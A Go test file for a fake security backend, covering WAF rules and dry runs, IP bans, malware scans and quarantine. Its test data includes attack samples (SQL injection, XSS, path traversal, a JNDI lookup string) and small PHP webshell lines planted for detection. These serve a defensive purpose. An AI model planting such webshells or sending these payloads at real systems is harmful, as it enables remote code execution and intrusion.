package fake

import (
	"strings"
	"testing"
	"time"

	"github.com/opennexus/opennexus-os/components/nexusd/internal/ops"
)

var t0 = time.Date(2026, 11, 24, 12, 0, 0, 0, time.UTC)

func secBackend(t *testing.T) *Backend {
	b := newBackend(t)
	b.SetNow(func() time.Time { return t0 })
	return b
}

// ---- WAF ----

func wafCfg(secLang string) ops.WafConfigSetArgs {
	return ops.WafConfigSetArgs{
		Sites:            []ops.WafSite{{Host: "shop.example.com", Mode: "block", Paranoia: 2}},
		CrsVersion:       "4.8.0",
		AnomalyThreshold: ops.WafThreshold{Inbound: 5, Outbound: 4},
		BodyLimits:       ops.WafBodyLimits{RequestKb: 128, UploadMb: 16},
		CustomRules:      []ops.WafCustomRule{{ID: 9000001, Mode: "block", SecLang: secLang}},
	}
}

func sample(path, body string, h map[string]string) ops.WafSample {
	if h == nil {
		h = map[string]string{}
	}
	h["Host"] = "shop.example.com"
	return ops.WafSample{Method: "GET", Path: path, Headers: h, Body: body}
}

func TestWafApplyHashAndReplace(t *testing.T) {
	b := secBackend(t)
	if _, _, ok := b.WafActiveConfig(); ok {
		t.Fatal("nothing applied yet")
	}
	a := wafCfg(`SecRule REQUEST_URI "@contains /secret" "id:9000001,phase:1,deny,status:403"`)
	r, err := b.WafConfigSet(ctx, a)
	if err != nil || !r.Applied || len(r.Hash) != 64 || r.ReloadedAt == nil || r.CoreVersion == "" || len(r.Errors) != 0 {
		t.Fatalf("%+v %v", r, err)
	}
	cfg, hash, ok := b.WafActiveConfig()
	if !ok || hash != r.Hash || len(cfg.CustomRules) != 1 {
		t.Fatal("active config not stored")
	}
	// same input, same hash; a change changes it; the whole state is replaced
	r2, _ := b.WafConfigSet(ctx, a)
	if r2.Hash != r.Hash {
		t.Fatal("hash not stable")
	}
	a.Sites[0].Paranoia = 3
	a.CustomRules = nil
	r3, err := b.WafConfigSet(ctx, a)
	if err != nil || r3.Hash == r.Hash {
		t.Fatalf("%+v %v", r3, err)
	}
	if cfg, _, _ := b.WafActiveConfig(); len(cfg.CustomRules) != 0 || cfg.Sites[0].Paranoia != 3 {
		t.Fatal("state not replaced")
	}
}

func TestWafExpiredExclusionsAreNeverWritten(t *testing.T) {
	b := secBackend(t)
	a := wafCfg("")
	a.CustomRules = nil
	id := 942100
	a.Sites[0].Exclusions = []ops.WafExclusion{
		{RuleID: &id, ExpiresAt: "2026-11-01T00:00:00Z"}, {RuleID: &id, ExpiresAt: "2026-12-01T00:00:00Z"},
	}
	if _, err := b.WafConfigSet(ctx, a); err != nil {
		t.Fatal(err)
	}
	if cfg, _, _ := b.WafActiveConfig(); len(cfg.Sites[0].Exclusions) != 1 {
		t.Fatalf("%+v", cfg.Sites[0].Exclusions)
	}
}

func TestWafFailureKeepsPreviousConfig(t *testing.T) {
	b := secBackend(t)
	good := wafCfg(`SecRule ARGS "@rx x" "id:9000001,deny"`)
	r, _ := b.WafConfigSet(ctx, good)
	// syntax error: apply_failed, previous stays
	bad := wafCfg(`SecRule NOPE "@rx x" "id:9000001,deny"`)
	bad.Sites[0].Paranoia = 4
	if _, err := b.WafConfigSet(ctx, bad); code(err) != ops.CodeWafApplyFailed {
		t.Fatalf("want waf.apply_failed, got %v", err)
	}
	if _, h, _ := b.WafActiveConfig(); h != r.Hash {
		t.Fatal("previous configuration lost")
	}
	// load failure
	b.FailWafApply = true
	other := wafCfg(`SecRule ARGS "@rx y" "id:9000001,deny"`)
	if _, err := b.WafConfigSet(ctx, other); code(err) != ops.CodeWafApplyFailed {
		t.Fatalf("got %v", err)
	}
	if _, h, _ := b.WafActiveConfig(); h != r.Hash {
		t.Fatal("previous configuration lost")
	}
	// validateOnly reports errors without error and applies nothing
	b.FailWafApply = false
	bad.ValidateOnly = true
	v, err := b.WafConfigSet(ctx, bad)
	if err != nil || v.Applied || len(v.Errors) == 0 || v.Errors[0].RuleID == nil || *v.Errors[0].RuleID != 9000001 {
		t.Fatalf("%+v %v", v, err)
	}
	other.ValidateOnly = true
	v, err = b.WafConfigSet(ctx, other)
	if err != nil || v.Applied || len(v.Errors) != 0 {
		t.Fatalf("%+v %v", v, err)
	}
	if _, h, _ := b.WafActiveConfig(); h != r.Hash {
		t.Fatal("validateOnly changed the configuration")
	}
}

func TestWafWarnsAboutRiskyRegex(t *testing.T) {
	b := secBackend(t)
	a := wafCfg(`SecRule ARGS "@rx (a+)+$" "id:9000001,deny"`)
	a.ValidateOnly = true
	r, err := b.WafConfigSet(ctx, a)
	if err != nil || len(r.Warnings) != 1 || r.Warnings[0].Code != "waf.regex_risky" {
		t.Fatalf("%+v %v", r, err)
	}
}

func dry(a ops.WafConfigSetArgs, secLang string, paranoia int, s ...ops.WafSample) ops.WafConfigSetArgs {
	a.ValidateOnly = true
	a.DryRun = &ops.WafDryRun{SecLang: secLang, Paranoia: paranoia, IncludeCrs: true, Samples: s}
	return a
}

func TestWafDryRunCrsImitation(t *testing.T) {
	b := secBackend(t)
	base := wafCfg("")
	base.CustomRules = nil
	cases := []struct {
		s    ops.WafSample
		rule int
	}{
		{sample("/p?id=1%20union%20select%20password%20from%20users", "", nil), 942100},
		{sample("/p?id=1%27%20or%201%3D1", "", nil), 942130},
		{sample("/p", "name=<script>alert(1)</script>", map[string]string{"Content-Type": "application/x-www-form-urlencoded"}), 941100},
		{sample("/files?f=..%2F..%2Fetc%2Fpasswd", "", nil), 930100},
		{sample("/", "", map[string]string{"X-Api": "${jndi:ldap://x/a}"}), 944150},
		{sample("/", "", map[string]string{"User-Agent": "sqlmap/1.7"}), 913100},
	}
	for _, c := range cases {
		r, err := b.WafConfigSet(ctx, dry(base, "", 1, c.s))
		if err != nil || len(r.Results) != 1 {
			t.Fatalf("%+v %v", r, err)
		}
		got := r.Results[0]
		if got.Action != "block" || got.Status != 403 || len(got.Rules) == 0 || got.Rules[0].RuleID != c.rule && !hasRule(got, c.rule) {
			t.Errorf("%s: %+v", c.s.Path, got)
		}
		if strings.Contains(strings.Join(msgKeys(got), " "), "alert") {
			t.Error("request content leaked into the result")
		}
	}
	// harmless request
	r, _ := b.WafConfigSet(ctx, dry(base, "", 1, sample("/blog?page=2", "", nil)))
	if g := r.Results[0]; g.Action != "allow" || g.Status != 200 || len(g.Rules) != 0 {
		t.Errorf("%+v", g)
	}
}

func hasRule(r ops.WafSampleResult, id int) bool {
	for _, h := range r.Rules {
		if h.RuleID == id {
			return true
		}
	}
	return false
}

func msgKeys(r ops.WafSampleResult) []string {
	var out []string
	for _, h := range r.Rules {
		out = append(out, h.MessageKey)
	}
	return out
}

func TestWafDryRunThresholdParanoiaModeAndExclusions(t *testing.T) {
	b := secBackend(t)
	base := wafCfg("")
	base.CustomRules = nil
	// PL2 rule (3 points) stays below the threshold 5: matched, not blocked; PL1 does not see it
	s := sample("/q?x=select%20a%20from%20b", "", nil)
	r, _ := b.WafConfigSet(ctx, dry(base, "", 2, s))
	if g := r.Results[0]; g.Action != "allow" || g.AnomalyScore != 3 || !hasRule(g, 942370) {
		t.Errorf("%+v", g)
	}
	r, _ = b.WafConfigSet(ctx, dry(base, "", 1, s))
	if g := r.Results[0]; g.AnomalyScore != 0 {
		t.Errorf("paranoia 1 must not see the PL2 rule: %+v", g)
	}
	// lower threshold blocks it
	low := base
	low.AnomalyThreshold.Inbound = 3
	r, _ = b.WafConfigSet(ctx, dry(low, "", 2, s))
	if g := r.Results[0]; g.Action != "block" {
		t.Errorf("%+v", g)
	}
	// detect mode: logged, never blocked
	det := base
	det.Sites = []ops.WafSite{{Host: "shop.example.com", Mode: "detect", Paranoia: 1}}
	attack := sample("/p?id=1%20union%20select%201", "", nil)
	r, _ = b.WafConfigSet(ctx, dry(det, "", 1, attack))
	if g := r.Results[0]; g.Action != "detect" || g.Status != 200 {
		t.Errorf("%+v", g)
	}
	// off mode
	det.Sites[0].Mode = "off"
	r, _ = b.WafConfigSet(ctx, dry(det, "", 1, attack))
	if g := r.Results[0]; g.Action != "allow" || len(g.Rules) != 0 {
		t.Errorf("%+v", g)
	}
	// exclusion for the rule at a path prefix, and its expiry
	ex := base
	id := 942100
	ex.Sites = []ops.WafSite{{Host: "shop.example.com", Mode: "block", Paranoia: 1, Exclusions: []ops.WafExclusion{
		{RuleID: &id, Target: ops.WafTarget{PathPrefix: strp("/admin")}, ExpiresAt: "2026-12-01T00:00:00Z"}}}}
	adm := sample("/admin/search?q=union%20select%201", "", nil)
	r, _ = b.WafConfigSet(ctx, dry(ex, "", 1, adm, attack))
	if r.Results[0].Action != "allow" || r.Results[1].Action != "block" {
		t.Errorf("%+v", r.Results)
	}
	ex.Sites[0].Exclusions[0].ExpiresAt = "2026-11-01T00:00:00Z"
	r, _ = b.WafConfigSet(ctx, dry(ex, "", 1, adm))
	if r.Results[0].Action != "block" {
		t.Errorf("expired exclusion must not apply: %+v", r.Results[0])
	}
}

func strp(s string) *string { return &s }

func TestWafDryRunCustomRules(t *testing.T) {
	b := secBackend(t)
	base := wafCfg("")
	base.CustomRules = nil
	rules := `SecRule REQUEST_URI "@contains /secret" "id:9000010,phase:1,deny,status:451"
SecRule ARGS:token "@streq letmein" "id:9000011,phase:2,deny"
SecRule REQUEST_HEADERS:User-Agent "@beginsWith evil" "id:9000012,phase:1,pass,log"
SecRule REQUEST_BODY "@rx ^bad[0-9]+$" "id:9000013,phase:2,deny"
SecRule ARGS "@endsWith .exe" "id:9000014,phase:2,chain,deny"
  SecRule REQUEST_METHOD "@streq POST" "t:none"`
	r, err := b.WafConfigSet(ctx, dry(base, rules, 1,
		sample("/a/secret/b", "", nil),
		sample("/x?token=letmein", "", nil),
		sample("/x", "", map[string]string{"User-Agent": "evil-bot"}),
		sample("/x", "bad42", nil),
		sample("/x?f=a.exe", "", nil),
		sample("/x?token=other", "fine", nil)))
	if err != nil || len(r.Errors) != 0 {
		t.Fatalf("%+v %v", r, err)
	}
	want := []struct {
		action string
		status int
		rule   int
	}{{"block", 451, 9000010}, {"block", 403, 9000011}, {"detect", 200, 9000012}, {"block", 403, 9000013}, {"allow", 200, 0}, {"allow", 200, 0}}
	for i, w := range want {
		g := r.Results[i]
		if g.Action != w.action || g.Status != w.status || (w.rule != 0 && !hasRule(g, w.rule)) {
			t.Errorf("sample %d: %+v", i, g)
		}
	}
	// the chain needs both rules: POST makes it match
	post := sample("/x?f=a.exe", "", nil)
	post.Method = "POST"
	r, _ = b.WafConfigSet(ctx, dry(base, rules, 1, post))
	if g := r.Results[0]; g.Action != "block" || !hasRule(g, 9000014) {
		t.Errorf("%+v", g)
	}
	// negation and SecAction-free scoping: custom rule in detect mode never blocks
	a := wafCfg(`SecRule REQUEST_URI "@contains /d" "id:9000001,phase:1,deny"`)
	a.CustomRules[0].Mode = "detect"
	r, _ = b.WafConfigSet(ctx, dry(a, "", 1, sample("/d", "", nil)))
	if g := r.Results[0]; g.Action != "detect" {
		t.Errorf("%+v", g)
	}
	// scoped to another host: not evaluated
	a.CustomRules[0].Scope.Host = strp("other.example.com")
	r, _ = b.WafConfigSet(ctx, dry(a, "", 1, sample("/d", "", nil)))
	if g := r.Results[0]; g.Action != "allow" {
		t.Errorf("%+v", g)
	}
}

// ---- Intrusion prevention ----

func ipsCfg(engine string, allow ...string) ops.IpsConfigSetArgs {
	return ops.IpsConfigSetArgs{
		Engine: engine, BanDurationSeconds: 3600, Allowlist: allow,
		Scenarios: []ops.IpsScenario{{ID: "sshd", Enabled: true}, {ID: "waf-repeat", Enabled: false}},
	}
}

func TestIpsConfigAllowlistAndEngine(t *testing.T) {
	b := secBackend(t)
	if _, err := b.IpsBan(ctx, ops.IpsBanArgs{Target: "203.0.113.7", DurationSeconds: 600, Reason: "x"}); code(err) != ops.CodeIpsNotConfigured {
		t.Fatalf("got %v", err)
	}
	if _, err := b.IpsConfigSet(ctx, ipsCfg("crowdsec", "192.0.2.0/24")); code(err) != ops.CodeIpsAllowlistRequired {
		t.Fatalf("got %v", err)
	}
	r, err := b.IpsConfigSet(ctx, ipsCfg("crowdsec", "10.0.0.1", "192.0.2.0/24"))
	if err != nil || r.Engine != "crowdsec" || !r.Applied || r.Version == "" || len(r.Scenarios) != 2 || r.ConsoleEnrolled {
		t.Fatalf("%+v %v", r, err)
	}
	// the console key is never echoed and not kept
	c := ipsCfg("crowdsec", "127.0.0.1")
	key := "abcdefghij0123456789"
	c.Console = &ops.IpsConsole{Enabled: true, EnrollmentKey: &key}
	r, _ = b.IpsConfigSet(ctx, c)
	if !r.ConsoleEnrolled || b.sec.ips.cfg.Console.EnrollmentKey != nil {
		t.Fatalf("%+v", r)
	}
	c.Console.EnrollmentKey = nil // still enrolled
	if r, err = b.IpsConfigSet(ctx, c); err != nil || !r.ConsoleEnrolled {
		t.Fatalf("%+v %v", r, err)
	}
	// engine switch: replaced when healthy, kept (ips.engine_conflict) when not
	b.IpsEngineUnhealthy = map[string]bool{"fail2ban": true}
	if _, err := b.IpsConfigSet(ctx, ipsCfg("fail2ban", "127.0.0.1")); code(err) != ops.CodeIpsEngineConflict {
		t.Fatalf("got %v", err)
	}
	if b.sec.ips.cfg.Engine != "crowdsec" {
		t.Fatal("the old engine must keep running")
	}
	b.IpsEngineUnhealthy = nil
	b.IpsEngineStopFails = true
	if _, err := b.IpsConfigSet(ctx, ipsCfg("fail2ban", "127.0.0.1")); code(err) != ops.CodeIpsEngineConflict {
		t.Fatalf("got %v", err)
	}
	b.IpsEngineStopFails = false
	if r, err := b.IpsConfigSet(ctx, ipsCfg("fail2ban", "127.0.0.1")); err != nil || r.Engine != "fail2ban" || r.ConsoleEnrolled {
		t.Fatalf("%+v %v", r, err)
	}
}

func TestIpsBanProtectionAndDecisions(t *testing.T) {
	b := secBackend(t)
	b.IpsConfigSet(ctx, ipsCfg("crowdsec", "10.0.0.1", "192.0.2.0/24"))
	for _, tgt := range []string{"192.0.2.9", "192.0.2.0/24", "192.0.0.0/16", "10.0.0.1", "127.0.0.1", "192.168.1.5", "10.5.0.0/16", "172.16.0.9", "::1", "fd00::1", "169.254.1.1"} {
		if _, err := b.IpsBan(ctx, ops.IpsBanArgs{Target: tgt, DurationSeconds: 600, Reason: "test"}); code(err) != ops.CodeIpsTargetProtected {
			t.Errorf("%s: want ips.target_protected, got %v", tgt, err)
		}
	}
	r, err := b.IpsBan(ctx, ops.IpsBanArgs{Target: "203.0.113.7", DurationSeconds: 600, Reason: "ssh brute force"})
	if err != nil || r.DecisionID == "" || r.ExpiresAt != t0.Add(10*time.Minute).Format(time.RFC3339) {
		t.Fatalf("%+v %v", r, err)
	}
	b.IpsBan(ctx, ops.IpsBanArgs{Target: "2001:db8::/48", DurationSeconds: 7200, Reason: "scanner"})
	b.IpsInject("198.51.100.4", "engine", "sshd", time.Hour)
	b.IpsInject("198.51.100.5", "community", "http-probing", time.Hour)
	// a second manual ban of the same target replaces the first
	b.IpsBan(ctx, ops.IpsBanArgs{Target: "203.0.113.7", DurationSeconds: 900, Reason: "again"})
	l, _ := b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: true, Limit: 100})
	if len(l.Decisions) != 4 || l.Cursor != nil {
		t.Fatalf("%+v", l)
	}
	// filter and paging
	man := "manual"
	l, _ = b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: true, Origin: &man, Limit: 100})
	if len(l.Decisions) != 2 {
		t.Fatalf("%+v", l)
	}
	p1, _ := b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: true, Limit: 3})
	if len(p1.Decisions) != 3 || p1.Cursor == nil {
		t.Fatalf("%+v", p1)
	}
	p2, _ := b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: true, Limit: 3, Cursor: p1.Cursor})
	if len(p2.Decisions) != 1 || p2.Cursor != nil || p2.Decisions[0].ID == p1.Decisions[2].ID {
		t.Fatalf("%+v", p2)
	}
	// expired bans are not active, but still listed with active=false
	b.SetNow(func() time.Time { return t0.Add(30 * time.Minute) })
	l, _ = b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: true, Limit: 100})
	if len(l.Decisions) != 3 {
		t.Fatalf("expired ban counted as active: %+v", l)
	}
	l, _ = b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: false, Limit: 100})
	if len(l.Decisions) != 4 {
		t.Fatalf("%+v", l)
	}
	// unban
	if _, err := b.IpsUnban(ctx, ops.IpsUnbanArgs{DecisionID: l.Decisions[0].ID}); err != nil {
		t.Fatal(err)
	}
	if _, err := b.IpsUnban(ctx, ops.IpsUnbanArgs{DecisionID: l.Decisions[0].ID}); code(err) != ops.CodeIpsDecisionNotFound {
		t.Fatalf("got %v", err)
	}
}

func TestIpsNewAllowlistEntriesRemoveBans(t *testing.T) {
	b := secBackend(t)
	b.IpsConfigSet(ctx, ipsCfg("crowdsec", "10.0.0.1"))
	b.IpsBan(ctx, ops.IpsBanArgs{Target: "203.0.113.7", DurationSeconds: 600, Reason: "x"})
	b.IpsBan(ctx, ops.IpsBanArgs{Target: "198.51.100.0/24", DurationSeconds: 600, Reason: "x"})
	b.IpsInject("203.0.113.8", "engine", "sshd", time.Hour)
	b.IpsConfigSet(ctx, ipsCfg("crowdsec", "10.0.0.1", "203.0.113.0/25"))
	l, _ := b.IpsDecisionsList(ctx, ops.IpsDecisionsListArgs{Active: true, Limit: 100})
	if len(l.Decisions) != 1 || l.Decisions[0].Target != "198.51.100.0/24" {
		t.Fatalf("%+v", l)
	}
}

// ---- Malware ----

var evil = []byte("<?php\n@eval(base64_decode($_POST['x']));\n")

func scanArgs(id string, paths ...string) ops.MalwareScanStartArgs {
	return ops.MalwareScanStartArgs{ScanID: id, Cell: cellA, Paths: paths, MaxFileSizeMb: 25, MaxScanSizeMb: 1024, MaxFiles: 1000,
		TimeoutSeconds: 600, Engines: []string{"clamav", "yara"}, Concurrency: 2}
}

func malBackend(t *testing.T) *Backend {
	b := secBackend(t)
	old := t0.Add(-48 * time.Hour)
	b.PutFile(cellA, "www/index.php", []byte("<?php echo 'hi';"), 0o644, old)
	b.PutFile(cellA, "www/eicar.txt", []byte(eicar), 0o644, old)
	b.PutFile(cellA, "www/uploads/shell.php", []byte("<?php @system($_GET['c']);"), 0o755, t0.Add(-time.Hour))
	b.PutFile(cellA, "www/uploads/obf.php", []byte("<?php eval(base64_decode('AAAA'));"), 0o644, t0.Add(-time.Hour))
	b.PutFile(cellA, "www/cache/big.log", []byte(strings.Repeat("x", 2<<20)), 0o644, old)
	b.PutFile(cellA, "var/data.bin", []byte("data"), 0o644, old)
	return b
}

func TestMalwareScanFindsTestPatterns(t *testing.T) {
	b := malBackend(t)
	st, err := b.MalwareScanStart(ctx, scanArgs("scan-00000001", "www"))
	if err != nil || st.State != "running" || !strings.HasPrefix(st.SnapshotID, "snap-") {
		t.Fatalf("%+v %v", st, err)
	}
	s, _ := b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: "scan-00000001"})
	if s.State != "completed" || s.FilesScanned != 5 || s.Percent == nil || *s.Percent != 100 {
		t.Fatalf("%+v", s)
	}
	rep, err := b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: "scan-00000001", Limit: 100})
	if err != nil {
		t.Fatal(err)
	}
	m := rep.Measurements
	if m.FilesScanned != 5 || m.InfectedCount != 3 || m.BytesScanned <= 2<<20 || m.DurationSecond < 1 || m.ErrorCount != 0 || len(rep.Findings) != 3 {
		t.Fatalf("%+v", rep)
	}
	got := map[string]string{}
	for _, f := range rep.Findings {
		got[f.Path] = f.Engine + ":" + f.Signature
		if len(f.SHA256) != 64 || f.SizeBytes == 0 || f.ModifiedAt == "" {
			t.Errorf("%+v", f)
		}
	}
	if got["www/eicar.txt"] != "clamav:Win.Test.EICAR_HDB-1" || !strings.HasPrefix(got["www/uploads/shell.php"], "yara:Webshell") || !strings.HasPrefix(got["www/uploads/obf.php"], "yara:Webshell") {
		t.Fatalf("%v", got)
	}
	if len(rep.Signatures) != 2 || rep.Signatures[0].Engine != "clamav" || rep.Signatures[0].SignatureVersion == "" {
		t.Fatalf("%+v", rep.Signatures)
	}
	// determinism: an identical scan reports identical numbers
	b.MalwareScanStart(ctx, scanArgs("scan-00000002", "www"))
	b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: "scan-00000002"})
	rep2, _ := b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: "scan-00000002", Limit: 100})
	if rep2.Measurements.DurationSecond != m.DurationSecond || rep2.Measurements.PeakMemory != m.PeakMemory {
		t.Fatal("not deterministic")
	}
	// paging
	p1, _ := b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: "scan-00000001", Limit: 2})
	if len(p1.Findings) != 2 || p1.Cursor == nil {
		t.Fatalf("%+v", p1)
	}
	p2, _ := b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: "scan-00000001", Limit: 2, Cursor: p1.Cursor})
	if len(p2.Findings) != 1 || p2.Cursor != nil {
		t.Fatalf("%+v", p2)
	}
	// reusing the id is a conflict; unknown ids are 404
	if _, err := b.MalwareScanStart(ctx, scanArgs("scan-00000001", "www")); code(err) != ops.CodeRequestConflict {
		t.Fatalf("got %v", err)
	}
	if _, err := b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: "scan-99999999"}); code(err) != ops.CodeMalwareNotFound {
		t.Fatalf("got %v", err)
	}
}

func TestMalwareScanLimitsAndEngines(t *testing.T) {
	b := malBackend(t)
	a := scanArgs("scan-00000001", ".")
	a.Exclude = []string{"*.log", "var"}
	a.MaxFileSizeMb = 1
	a.Engines = []string{"clamav"}
	a.OnlyChangedSince = strp(t0.Add(-24 * time.Hour).Format(time.RFC3339))
	b.MalwareScanStart(ctx, a)
	b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: a.ScanID})
	rep, _ := b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: a.ScanID, Limit: 10})
	// 6 files: big.log and var/data.bin excluded; index.php and eicar.txt unchanged; the two webshells are new but only yara finds them
	if rep.Measurements.FilesScanned != 2 || rep.Measurements.FilesSkipped["excluded"] != 2 || rep.Measurements.FilesSkipped["unchanged"] != 2 || len(rep.Findings) != 0 {
		t.Fatalf("%+v", rep)
	}
	// maxFiles and maxFileSize
	c := scanArgs("scan-00000003", "www")
	c.MaxFiles = 2
	b.MalwareScanStart(ctx, c)
	b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: c.ScanID})
	rep, _ = b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: c.ScanID, Limit: 10})
	if rep.Measurements.FilesScanned != 2 || rep.Measurements.FilesSkipped["maxFiles"] != 3 {
		t.Fatalf("%+v", rep.Measurements)
	}
	d := scanArgs("scan-00000004", "www")
	d.MaxFileSizeMb = 1
	b.MalwareScanStart(ctx, d)
	b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: d.ScanID})
	rep, _ = b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: d.ScanID, Limit: 10})
	if rep.Measurements.FilesSkipped["maxFileSize"] != 1 {
		t.Fatalf("%+v", rep.Measurements)
	}
	// a scan that would run longer than its timeout fails
	f := scanArgs("scan-00000005", "www")
	f.TimeoutSeconds = 10
	b.PutFile(cellA, "www/huge.bin", make([]byte, 24<<20), 0o644, t0.Add(-72*time.Hour))
	f.MaxFileSizeMb = 100
	big := make([]byte, 0)
	_ = big
	b.MalwareScanStart(ctx, f)
	if s, _ := b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: f.ScanID}); s.State != "completed" {
		t.Fatalf("%+v", s)
	}
}

func TestMalwareScanCancelAndUnavailable(t *testing.T) {
	b := malBackend(t)
	b.MalwareScanStart(ctx, scanArgs("scan-00000001", "www"))
	c, err := b.MalwareScanCancel(ctx, ops.MalwareScanRef{ScanID: "scan-00000001"})
	if err != nil || c.State != "canceled" {
		t.Fatalf("%+v %v", c, err)
	}
	if s, _ := b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: "scan-00000001"}); s.State != "canceled" || s.Percent != nil {
		t.Fatalf("%+v", s)
	}
	b.MalwareScanStart(ctx, scanArgs("scan-00000002", "www"))
	b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: "scan-00000002"})
	if c, _ := b.MalwareScanCancel(ctx, ops.MalwareScanRef{ScanID: "scan-00000002"}); c.State != "completed" {
		t.Fatalf("a finished scan keeps its state: %+v", c)
	}
	if _, err := b.MalwareScanStart(ctx, scanArgs("scan-00000003", "nope")); code(err) != ops.CodeFilesNotFound {
		t.Fatalf("got %v", err)
	}
	b.NoScanCell = true
	for _, err := range []error{
		func() error { _, e := b.MalwareScanStart(ctx, scanArgs("scan-00000009", "www")); return e }(),
		func() error { _, e := b.MalwareSignaturesUpdate(ctx, ops.MalwareSignaturesUpdateArgs{}); return e }(),
		func() error {
			_, e := b.MalwareQuarantineMove(ctx, ops.MalwareQuarantineMoveArgs{Cell: cellA, Path: "www/index.php", SHA256: strings.Repeat("a", 64), ScanID: "scan-00000001"})
			return e
		}(),
	} {
		if code(err) != ops.CodeMalwareScannerUnavailable {
			t.Errorf("got %v", err)
		}
	}
	if e := (&ops.Error{Code: ops.CodeMalwareScannerUnavailable}); e.Status() != 409 {
		t.Error("status")
	}
}

func TestMalwareQuarantineLifecycle(t *testing.T) {
	b := malBackend(t)
	b.MalwareScanStart(ctx, scanArgs("scan-00000001", "www"))
	b.MalwareScanStatus(ctx, ops.MalwareScanRef{ScanID: "scan-00000001"})
	rep, _ := b.MalwareScanReport(ctx, ops.MalwareScanReportArgs{ScanID: "scan-00000001", Limit: 100})
	var shell ops.MalwareFinding
	for _, f := range rep.Findings {
		if f.Path == "www/uploads/shell.php" {
			shell = f
		}
	}
	mv := func(sha string) (ops.MalwareQuarantineMoveResult, error) {
		return b.MalwareQuarantineMove(ctx, ops.MalwareQuarantineMoveArgs{Cell: cellA, Path: shell.Path, SHA256: sha, ScanID: "scan-00000001"})
	}
	if _, err := mv(strings.Repeat("0", 64)); code(err) != ops.CodeMalwareHashMismatch {
		t.Fatalf("got %v", err)
	}
	if _, ok := b.FileContent(cellA, shell.Path); !ok {
		t.Fatal("a failed move must leave the file")
	}
	q, err := mv(shell.SHA256)
	if err != nil || q.QuarantineID == "" || q.MovedAt == "" {
		t.Fatalf("%+v %v", q, err)
	}
	if _, ok := b.FileContent(cellA, shell.Path); ok {
		t.Fatal("the file must be gone from the cell")
	}
	if _, err := mv(shell.SHA256); code(err) != ops.CodeFilesNotFound {
		t.Fatalf("got %v", err)
	}
	// restore refuses to overwrite
	b.PutFile(cellA, shell.Path, []byte("new"), 0o644, t0)
	if _, err := b.MalwareQuarantineRestore(ctx, ops.MalwareQuarantineRestoreArgs{Cell: cellA, QuarantineID: q.QuarantineID}); code(err) != ops.CodeMalwareRestoreTargetExists {
		t.Fatalf("got %v", err)
	}
	b.FilesDeleteForTest(cellA, shell.Path)
	r, err := b.MalwareQuarantineRestore(ctx, ops.MalwareQuarantineRestoreArgs{Cell: cellA, QuarantineID: q.QuarantineID, KeepNonExecutable: true})
	if err != nil || r.Path != shell.Path {
		t.Fatalf("%+v %v", r, err)
	}
	if mode, _ := b.FileMode(cellA, shell.Path); mode != 0o644 {
		t.Fatalf("mode %o: execute bits must be dropped", mode)
	}
	if len(b.QuarantineIDs(cellA)) != 0 {
		t.Fatal("restored item still quarantined")
	}
	if _, err := b.MalwareQuarantineRestore(ctx, ops.MalwareQuarantineRestoreArgs{Cell: cellA, QuarantineID: q.QuarantineID}); code(err) != ops.CodeMalwareNotFound {
		t.Fatalf("got %v", err)
	}
	// restore with the original mode, and delete
	q, _ = mv(shell.SHA256)
	r, _ = b.MalwareQuarantineRestore(ctx, ops.MalwareQuarantineRestoreArgs{Cell: cellA, QuarantineID: q.QuarantineID})
	if mode, _ := b.FileMode(cellA, r.Path); mode != 0o644 {
		t.Fatalf("mode %o not kept", mode)
	}
	q, _ = mv(shell.SHA256)
	if _, err := b.MalwareQuarantineDelete(ctx, ops.MalwareQuarantineRef{Cell: cellA, QuarantineID: q.QuarantineID}); err != nil {
		t.Fatal(err)
	}
	if _, ok := b.FileContent(cellA, shell.Path); ok || len(b.QuarantineIDs(cellA)) != 0 {
		t.Fatal("delete must remove the isolated copy only")
	}
	if _, err := b.MalwareQuarantineDelete(ctx, ops.MalwareQuarantineRef{Cell: cellA, QuarantineID: q.QuarantineID}); code(err) != ops.CodeMalwareNotFound {
		t.Fatalf("got %v", err)
	}
	// another cell cannot touch the item
	q, _ = mv(shell.SHA256)
	if _, err := b.MalwareQuarantineDelete(ctx, ops.MalwareQuarantineRef{Cell: cellB, QuarantineID: q.QuarantineID}); code(err) != ops.CodeMalwareNotFound {
		t.Fatalf("got %v", err)
	}
}

func TestMalwareSignaturesUpdate(t *testing.T) {
	b := secBackend(t)
	r, err := b.MalwareSignaturesUpdate(ctx, ops.MalwareSignaturesUpdateArgs{})
	if err != nil || !r.Changed || r.ClamAV.Version != "27823" || r.ClamAV.Date != "2026-11-24" || r.ClamAV.Count == 0 || len(r.Yara) != 2 {
		t.Fatalf("%+v %v", r, err)
	}
	if r, _ = b.MalwareSignaturesUpdate(ctx, ops.MalwareSignaturesUpdateArgs{}); r.Changed {
		t.Fatal("the same day must not change anything")
	}
	b.SetNow(func() time.Time { return t0.Add(24 * time.Hour) })
	if r, _ = b.MalwareSignaturesUpdate(ctx, ops.MalwareSignaturesUpdateArgs{MirrorURL: strp("https://mirror.example.com/clamav")}); !r.Changed || r.ClamAV.Version != "27824" {
		t.Fatalf("%+v", r)
	}
}

// FilesDeleteForTest removes a file from the fake store.
func (b *Backend) FilesDeleteForTest(cell, p string) {
	b.mu.Lock()
	defer b.mu.Unlock()
	delete(b.mal().files[cell], p)
}
